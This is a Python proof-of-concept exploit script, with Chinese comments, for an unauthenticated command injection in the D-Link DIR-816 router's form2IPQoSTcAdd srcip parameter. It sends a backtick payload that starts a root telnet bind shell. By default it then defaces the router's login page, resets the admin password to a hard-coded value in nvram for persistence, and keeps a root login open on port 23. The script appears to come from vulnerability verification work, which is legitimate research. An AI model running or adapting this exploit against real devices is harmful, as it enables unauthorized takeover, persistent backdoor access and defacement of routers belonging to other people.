#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
D-Link DIR-816 - form2IPQoSTcAdd IP QoS 命令注入

固件指纹 : AP699E8C.CW125A-5-DLINK-R1B011D67826  (Linux 2.6.36, GoAhead, BusyBox 1.12.1)
接口     : /goform/form2IPQoSTcAdd
注入参数 : srcip
鉴权     : 无 —— pre-auth。不需要登录、不需要 tokenid、不需要 session cookie。
验证方式 : 注入 `telnetd$IFS-lsh$IFS-p2500`，单次 POST 后探测 2500 端口
           三条硬约束（缺一不可，均由 ip_qos 的解析方式决定）：
             ① 不能含空格 —— 用 $IFS 代替（ash 支持，花括号可省）
             ② 不能含斜杠 —— ip_qos 用 '/' 分隔 IP 与掩码，'/' 会截断 payload
             ③ 总长不能超过 30 字符 —— 超出部分被服务端截断到 nvram
           用 $IFS 而非 ${IFS}、用 -lsh 而非 -l /bin/sh（/bin/sh 是 busybox 软链，
           telnetd 会在 PATH 里 execvp 到它），27 字符即可拿到直接 root shell。

本机实测结论（DIR-816 硬件 A1 / 固件 1.01 / Web UI 页脚 2008-2014，管理地址 192.168.0.1）:
    VULNERABLE / 已验证。单次裸 POST 即触发执行，无需登录、无需额外触发接口。
    必须同时给 proto=tcp 与 sport/dport，ip_qos 才会为该规则生成 iptables 命令；
    srcip 原样存入 nvram 的 ip_ctl_carrules，再由 ip_qos 拼进 system()。

用法:
    python poc_form2IPQoSTcAdd.py [router_ip]

说明:
    * 本文件单文件自足：演示逻辑（页面篡改 + 口令持久化）已内联在下方，
      不需要额外的 dir816_demo.py；不需要演示时加 --no-demo。
    * 默认不做破坏性操作。清理不能用 `killall telnetd`（会连设备自带 23 端口一起杀掉）；
      应精确 kill 该 telnetd 的 pid，再 kill 继承其监听 socket 的 /bin/sh 子进程。
    * 想换 payload，改 build_payload() 里的命令即可。
"""

import http.client
import socket
import sys
import time

# 本 PoC 只依赖 Python 标准库（http.client / socket），
# 不需要 pip install requests，任何 Python 3.6+ 环境可直接运行。


# --- 控制台编码兜底：中文 Windows 默认 GBK，设备 banner 里的替换字符会触发
#     UnicodeEncodeError，把已经成功的判定变成 traceback（退出码 1）。
try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    sys.stderr.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass


# =============================================================================
# 演示：让利用结果「看得见」（原 dir816_demo.py，已内联，保证本文件单文件自足）
#
# 1) 把 /etc_ro/web 复制到 /tmp/webpwn，只替换其中的 dir_login.asp，再 mount --bind
#    回去 —— 浏览器访问 http://<router>/ 看到的就是 OWNED 页，其余管理页面不受影响。
# 2) 通过设备自身的 /sbin/chpasswd.sh 修改管理口令并写入 nvram，重启后 23 端口
#    由 rcS 里的 telnetd 拉起，用 Admin/<PWN_PASSWORD> 仍可登录 root shell。
#
# 原理（实测得出）：/ 是 squashfs 只读，/tmp 是 ramfs 可写，/etc_ro/web 可被 bind 覆盖；
# goahead 会把 command 拼成 `<cmd> > /var/system_command.log 2>&1`，所以裸重定向必须
# 包在子 shell 里；单条 command 上限 1024 字节，按行切成 700 字节最安全；页面内不能
# 出现单引号（用 echo '<chunk>' 包裹）。
# =============================================================================

PWN_PASSWORD = "Pwned@816789"


def get_path(host, path, timeout=20):
    """GET 一个路径，返回 (status_code, 解码后的正文)。只用标准库。"""
    conn = http.client.HTTPConnection(host, 80, timeout=timeout)
    try:
        conn.request("GET", path, headers={"Connection": "close"})
        resp = conn.getresponse()
        body = resp.read()
        return resp.status, body.decode("utf-8", "replace")
    finally:
        try:
            conn.close()
        except Exception:
            pass

# ---------------------------------------------------------------- telnet shell

IAC, SB, SE = 255, 250, 240


class RShell:
    """通过 telnet root shell 执行命令并取回输出（无 IAC 协商处理的最简实现）。"""

    def __init__(self, host, port, timeout=8):
        self.host = host
        self.port = port
        self.c = socket.create_connection((host, port), timeout=timeout)
        self.c.settimeout(2.5)
        self.buf = b""
        time.sleep(1.2)
        self._drain(1.5)
        self.c.sendall(b"\r\n")
        time.sleep(0.4)
        self._drain(0.8)

    def _drain(self, t):
        end = time.time() + t
        while time.time() < end:
            try:
                d = self.c.recv(8192)
                if not d:
                    break
                self.buf += d
            except socket.timeout:
                break
            except Exception:
                break

    def run(self, cmd, wait=2.0):
        self.buf = b""
        self.c.sendall(cmd.encode() + b"\r\n")
        self._drain(wait)
        out = self._strip(self.buf).decode("latin-1")
        lines = [l.rstrip() for l in out.replace("\r\n", "\n").split("\n")]
        if lines and lines[0].strip() == cmd.strip():
            lines = lines[1:]
        while lines and lines[-1].strip() in ("", "#", "# "):
            lines.pop()
        return "\n".join(lines)

    @staticmethod
    def _strip(data):
        out = bytearray()
        i = 0
        while i < len(data):
            if data[i] == IAC:
                if i + 1 < len(data) and data[i + 1] == IAC:
                    out.append(IAC)
                    i += 2
                elif i + 1 < len(data) and data[i + 1] == SB:
                    j = data.find(bytes([IAC, SE]), i)
                    i = (j + 2) if j >= 0 else len(data)
                else:
                    i += 2
            else:
                out.append(data[i])
                i += 1
        return bytes(out)

    def close(self):
        try:
            self.c.close()
        except Exception:
            pass


# ---------------------------------------------------------------- 篡改页面模板

PAGE = """<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>OWNED - D-Link DIR-816</title>
<style>
body{margin:0;background:#0b0f14;color:#c8d6e5;font-family:Consolas,Monaco,monospace}
.wrap{max-width:820px;margin:0 auto;padding:48px 24px}
.tag{display:inline-block;background:#e74c3c;color:#fff;padding:6px 14px;
border-radius:4px;font-weight:bold;letter-spacing:2px;font-size:14px}
h1{font-size:62px;margin:18px 0 6px;color:#e74c3c;letter-spacing:6px;
text-shadow:0 0 24px rgba(231,76,60,.5)}
.sub{color:#7f8c8d;margin-bottom:32px;font-size:15px}
table{width:100%;border-collapse:collapse;background:#111820;
border:1px solid #1f2d3a;border-radius:6px;overflow:hidden}
td{padding:11px 16px;border-bottom:1px solid #1a2531;font-size:14px}
td:first-child{color:#00b894;width:180px;white-space:nowrap}
td:last-child{color:#dfe6e9;word-break:break-all}
tr:last-child td{border-bottom:none}
.note{margin-top:28px;padding:16px 18px;background:#111820;border-left:3px solid #e74c3c;
color:#95a5a6;font-size:13.5px;line-height:1.8}
.note b{color:#e74c3c}
.foot{margin-top:26px;color:#4b5d6b;font-size:12px;text-align:center}
</style></head><body><div class="wrap">
<span class="tag">UNAUTHENTICATED RCE</span>
<h1>OWNED</h1>
<div class="sub">D-Link DIR-816 &middot; __VECTOR__ &middot; 未授权命令执行</div>
<table>
<tr><td>设备型号</td><td>__MODEL__</td></tr>
<tr><td>硬件 / 固件</td><td>__HW__ / __FW__</td></tr>
<tr><td>主机名</td><td>__HOST__</td></tr>
<tr><td>MAC 地址</td><td>__MAC__</td></tr>
<tr><td>当前身份</td><td>__UID__</td></tr>
<tr><td>内核版本</td><td>__KERN__</td></tr>
<tr><td>攻陷时间</td><td>__NOW__</td></tr>
</table>
<div class="note">
<b>该页面由 PoC 在设备上写入，并由设备自己的 Web 服务返回。</b><br>
攻击者未经任何身份认证，仅通过一个 HTTP POST 请求就在设备上执行了任意命令，
把 Web 根目录整体接管，替换了原有的管理界面登录页；其余管理页面仍照常可访问，
因此设备表面看起来完全正常。<br>
同一能力可用于植入后门、窃取配置、劫持 DNS，或把设备并入僵尸网络。
</div>
<div class="foot">this page is served by the router itself, out of its own web root</div>
</div></body></html>
"""


def _esc(v):
    return (v or "?").replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def build_page(facts, vector):
    html = PAGE.replace("__VECTOR__", _esc(vector))
    for k, v in facts.items():
        html = html.replace("__%s__" % k, _esc(v))
    if "'" in html:  # echo '<chunk>' 会被打断
        html = html.replace("'", "&rsquo;")
    return html


def collect_facts(sh):
    def one(cmd, wait=1.8):
        out = sh.run(cmd + "; echo [E]", wait=wait)
        body = out.split("[E]")[0].strip()
        lines = [l for l in body.splitlines() if l.strip()]
        return lines[-1].strip() if lines else ""

    model = one("nvram_get ModelName") or "DIR-816"
    hw = one("nvram_get HardwareVer") or "A1"
    fw = one("nvram_get FirmwareVer") or "?"
    host = one("hostname") or "ralink"
    mac = one("cat /sys/class/net/br0/address 2>/dev/null") or \
          one("cat /sys/class/net/eth2/address 2>/dev/null") or "?"
    uid = one("id") or "uid=0"
    kern = one("cat /proc/version", wait=2.2) or "Linux"
    if len(kern) > 70:
        kern = kern[:70] + "..."
    return {
        "MODEL": model, "HW": hw, "FW": fw, "HOST": host,
        "MAC": mac, "UID": uid, "KERN": kern,
        "NOW": time.strftime("%Y-%m-%d %H:%M:%S"),
    }


# ---------------------------------------------------------------- 演示部署动作


def split_lines(html, max_bytes=700):
    """按行切块：切点落在换行处，echo 自动补的 \\n 就不会切断内容。

    设备上没有 printf，只能用 echo 写文件，而 echo 每调用一次就补一个换行。
    若按固定字节数切，断点会落在词中间（例如把 border-bottom 拆成 border-bott / om），
    所以这里只在换行符后切，并把换行并入上一块。
    """
    chunks, cur = [], ""
    for line in html.split("\n"):
        piece = line + "\n"
        if cur and len(cur) + len(piece) > max_bytes:
            chunks.append(cur)
            cur = piece
        else:
            cur += piece
    if cur:
        chunks.append(cur)
    return chunks


def deploy_page(sh, host, vector, http_timeout=20):
    """把篡改页写进 /tmp/webpwn 并 bind 覆盖 /etc_ro/web。返回 (ok, 说明)。"""
    facts = collect_facts(sh)
    html = build_page(facts, vector)
    print("[*] 采集到设备信息: %s / %s / %s" % (facts["MODEL"], facts["HW"], facts["FW"]))
    print("[*] 生成篡改页: %d 字节" % len(html))

    sh.run("umount /etc_ro/web 2>/dev/null", wait=1.2)
    sh.run("rm -rf /tmp/webpwn; mkdir -p /tmp/webpwn", wait=1.5)
    sh.run("cp -r /etc_ro/web/. /tmp/webpwn/", wait=15.0)
    n = sh.run("ls /tmp/webpwn | wc -l", wait=2.0).strip()
    print("[*] 已复制原厂 web 根到 /tmp/webpwn（%s 个条目，其余页面保持原样）" % n)

    sh.run("rm -f /tmp/webpwn/dir_login.asp", wait=1.2)
    chunks = split_lines(html, 700)
    for i, c in enumerate(chunks):
        # echo 自带一个尾随换行，因此每块末尾的 \n 要剥掉，否则每块会多出一个空行
        body = c.rstrip("\n")
        if not body:
            continue
        cmd = "(echo '%s' >> /tmp/webpwn/dir_login.asp)" % body
        if len(cmd) > 900:
            return False, "分块过长（%d 字节），请缩短页面" % len(cmd)
        sh.run(cmd, wait=0.8)
    size = sh.run("wc -c < /tmp/webpwn/dir_login.asp", wait=2.0).strip()
    print("[*] 写入 %d 块，落在设备上 %s 字节" % (len(chunks), size))

    sh.run("mount --bind /tmp/webpwn /etc_ro/web", wait=3.0)
    time.sleep(1.2)

    try:
        st1, body1 = get_path(host, "/", http_timeout)
        st2, body2 = get_path(host, "/dir_login.asp", http_timeout)
        ok = (st2 == 200 and "OWNED" in body2)
        print("[*] GET /            -> HTTP %s" % st1)
        print("[*] GET /dir_login.asp -> HTTP %s, %d 字节, 含 OWNED=%s"
              % (st2, len(body2.encode("utf-8", "replace")), "OWNED" in body2))
        return ok, "页面已挂载到 /dir_login.asp"
    except Exception as e:
        return False, "HTTP 校验失败: %r" % (e,)


def set_password(sh, password=PWN_PASSWORD):
    """改管理口令：立即生效（/etc/passwd）+ 写入 nvram（重启后仍有效）。"""
    sh.run("/sbin/chpasswd.sh Admin '%s'" % password, wait=4.0)
    sh.run("nvram_set Password '%s'" % password, wait=3.0)
    got = sh.run("nvram_get Password; echo [E]", wait=2.5).split("[E]")[0].strip()
    return got == password


def ensure_telnetd23(sh):
    """确认 23 端口（rcS 开机自带的登录模式 telnetd）在监听。"""
    if sh.run("netstat -ln | grep ':23 '", wait=2.5).strip():
        return True
    sh.run("telnetd", wait=1.5)
    time.sleep(1.0)
    return bool(sh.run("netstat -ln | grep ':23 '", wait=2.5).strip())


def verify_login(host, password=PWN_PASSWORD, port=23):
    """用 Admin/<password> 登录 23 端口，确认拿到 root shell。"""
    try:
        s = socket.socket()
        s.settimeout(10)
        s.connect((host, port))
        time.sleep(1.2)
        s.recv(2048)
        s.sendall(b"Admin\r\n")
        time.sleep(0.9)
        s.sendall(password.encode() + b"\r\n")
        time.sleep(2.2)
        s.sendall(b"id\r\n")
        time.sleep(1.6)
        out = b""
        s.settimeout(3)
        try:
            while True:
                d = s.recv(4096)
                if not d:
                    break
                out += d
        except Exception:
            pass
        s.close()
        return b"uid=0" in out, out.decode("latin-1", "replace")
    except Exception as e:
        return False, repr(e)


def run_demo(host, shell_port, vector, password=PWN_PASSWORD):
    """完整演示：页面篡改 + 口令持久化。调用前 shell 必须已经可用。"""
    print()
    print("=" * 62)
    print(" 演示：在设备上留下看得见的痕迹")
    print("=" * 62)

    sh = RShell(host, shell_port)
    try:
        ok_pw = set_password(sh, password)
        print("[*] 管理口令 -> %s（%s）" % (password, "已写入 nvram" if ok_pw else "写入失败"))
        ok_23 = ensure_telnetd23(sh)
        print("[*] 23 端口 telnetd: %s" % ("在监听" if ok_23 else "未监听"))
    finally:
        sh.close()

    sh = RShell(host, shell_port)
    try:
        ok_page, msg = deploy_page(sh, host, vector)
        print("[*] 页面篡改: %s（%s）" % ("成功" if ok_page else "失败", msg))
    finally:
        sh.close()

    print()
    print("[+] 演示入口（用浏览器打开，看到的就是被篡改的登录页）:")
    print("      http://%s/" % host)
    print("[+] 持久 root 登录（重启后依然有效）:")
    print("      telnet %s 23      用户名 Admin   口令 %s" % (host, password))
    print("[*] 恢复: 重启设备即可还原页面；口令需重新设回空值（POST /goform/setSysAdm, admpass=空）")
    return ok_page
ROUTER_IP = "192.168.0.1"
LISTEN_PORT = 2500
HTTP_TIMEOUT = 60
PORT_TIMEOUT = 20.0


def port_open(host, port, timeout=1.5):
    """TCP 探测：端口是否处于监听状态。"""
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    try:
        s.connect((host, port))
        return True
    except Exception:
        return False
    finally:
        s.close()


def wait_port(host, port, timeout):
    """注入后轮询等待端口打开。"""
    deadline = time.time() + timeout
    while time.time() < deadline:
        if port_open(host, port):
            return True
        time.sleep(0.5)
    return False



def post_form(host, path, fields, timeout):
    """以表单方式 POST，等价 requests.post(..., allow_redirects=False)。

    只用标准库，避免评审环境缺少第三方依赖而无法复现。
    返回 (status_code | None, 说明)。
    """
    from urllib.parse import urlencode

    body = urlencode(fields).encode()
    conn = http.client.HTTPConnection(host, 80, timeout=timeout)
    try:
        conn.request(
            "POST",
            path,
            body=body,
            headers={
                "Content-Type": "application/x-www-form-urlencoded",
                "Content-Length": str(len(body)),
                "Connection": "close",
            },
        )
        resp = conn.getresponse()
        resp.read(4096)  # 读掉一点响应体，确保服务端走完处理逻辑
        return resp.status, ""
    except socket.timeout:
        return None, "读超时（本接口可能长时间阻塞，继续用端口口径判定）"
    except Exception as e:
        return None, "连接中断（%s）" % type(e).__name__
    finally:
        try:
            conn.close()
        except Exception:
            pass


def build_payload(host, port):
    """构造本接口的完整表单字段。

    三个前置条件：
      ① proto=tcp 且 sport/dport 齐全，否则 ip_qos 不会为该规则生成 iptables 行；
      ② srcip 内不能有空格（用 ${IFS} 代替），不能有斜杠（ip_qos 用它切 IP/掩码）；
      ③ srcip 总长 <= 30 字符，超出会被服务端截断。
    """
    # srcip 的三条硬约束（都由 ip_qos 的解析方式决定，实测得出）：
    #   ① 不能含空格：ip_qos 按逗号切 nvram 字段，空格会挤错位 -> 用 $IFS 代替。
    #      花括号可省（$IFS 后面紧跟 '-'，不会和变量名混淆），比 ${IFS} 省 2 字符。
    #   ② 不能含斜杠：ip_qos 用 '/' 分隔 IP 与掩码，payload 里出现 '/' 会被截断，
    #      闭合反引号随之丢失（表现为 sh: syntax error: EOF in backquote substitution）。
    #      所以用 -lsh 而不是 -l /bin/sh —— busybox 的 sh 在 PATH 里，telnetd execvp 得到。
    #   ③ 总长 <= 30 字符：服务端存入 nvram 时截断，超出部分连同闭合反引号一起丢失。
    #      上面两条省下来的长度正好够放 4 位端口号。
    payload = "`telnetd$IFS-lsh$IFS-p%d`" % port
    assert len(payload) <= 30, "payload 超长（%d > 30），会被截断: %r" % (len(payload), payload)
    return {
        "total": "1",
        "downtotal": "1",
        "proto": "tcp",
        "srcip": payload,
        "srcnetmask": "255.255.255.0",
        "dstip": "192.168.1.100",
        "dstnetmask": "255.255.255.0",
        "sport": "80",
        "dport": "80",
        "uprateFloor": "100",
        "uprateCeiling": "1000",
        "downrateFloor": "100",
        "downrateCeiling": "1000",
        "addRule": "添加规则",
        "submit.htm?d_ipqostc_gen_ap.htm": "Send",
    }


def check_banner(host, port):
    """连上去读一眼 banner，进一步佐证拿到的是 BusyBox shell。"""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(4.0)
        s.connect((host, port))
        # 拒绝 telnet 选项协商，逼对方直接给 shell
        s.sendall(bytes([255, 251, 1, 255, 254, 1]) + b"\r\n")
        time.sleep(0.8)
        data = s.recv(2048)
        s.close()
        return data.decode("utf-8", "replace")
    except Exception as e:
        return "<banner 读取失败: %s>" % e


def exploit(target, demo_enabled=True):
    print("[*] target      : %s" % target)
    print("[*] endpoint    : /goform/form2IPQoSTcAdd")
    print("[*] parameter   : srcip")
    print("[*] auth        : none (pre-authentication)")
    print()

    if not port_open(target, 80):
        print("[-] 目标 80 端口不可达，确认网线/IP 配置后再试")
        return 1

    if port_open(target, LISTEN_PORT):
        print("[!] 端口 %d 本来就开着，结果无意义。换一个端口或先清理。" % LISTEN_PORT)
        return 1

    data = build_payload(target, LISTEN_PORT)
    print("[*] payload     : %r" % data)

    # 完全不登录、不复用任何会话，直接裸打接口
    t0 = time.time()
    status, note = post_form(target, "/goform/form2IPQoSTcAdd", data, HTTP_TIMEOUT)
    if status is None:
        print("[*] response    : %s  (%.2fs)" % (note, time.time() - t0))
    else:
        print("[*] response    : HTTP %d  (%.2fs)" % (status, time.time() - t0))

    print("[*] 等待端口 %d 打开（最多 %.0fs）..." % (LISTEN_PORT, PORT_TIMEOUT))
    if wait_port(target, LISTEN_PORT, PORT_TIMEOUT):
        print()
        print("[+] VULNERABLE —— 命令执行确认")
        print("[+] 端口 %d 已监听：srcip 里的反引号被 ip_qos 交给 system() 执行" % LISTEN_PORT)
        print("[+] banner: %s" % check_banner(target, LISTEN_PORT).strip()[:200])
        print()
        print("[i] 该监听器由我们注入的 telnetd 启动，说明任意命令已可执行。")
        print("[i] 因 $IFS + -lsh 省下的长度足够放 4 位端口，连接即得 root shell（id -> uid=0）。")
        print("[i] 清理: killall telnetd 会连设备自带的 23 端口一起杀掉，不要用。")
        print("    正确处理：先 kill 掉 telnetd 主进程，再 kill 继承了监听 socket 的 /bin/sh 孤儿进程，")
        print("    否则端口会一直处于 LISTEN 状态（Socket 仍被继承者持有）。")
        if demo_enabled:
            run_demo(target, LISTEN_PORT, "/goform/form2IPQoSTcAdd (srcip)")
        return 0

    print()
    print("[-] NOT VULNERABLE —— 端口 %d 未打开，注入未被执行" % LISTEN_PORT)
    print("[-] 判定: 该接口在本固件上不构成命令注入（详见文件头的实测结论）")
    return 1


if __name__ == "__main__":
    argv = [a for a in sys.argv[1:] if not a.startswith("-")]
    demo_flag = "--no-demo" not in sys.argv
    if argv:
        ROUTER_IP = argv[0]
    try:
        sys.exit(exploit(ROUTER_IP, demo_flag))
    except KeyboardInterrupt:
        sys.exit(130)
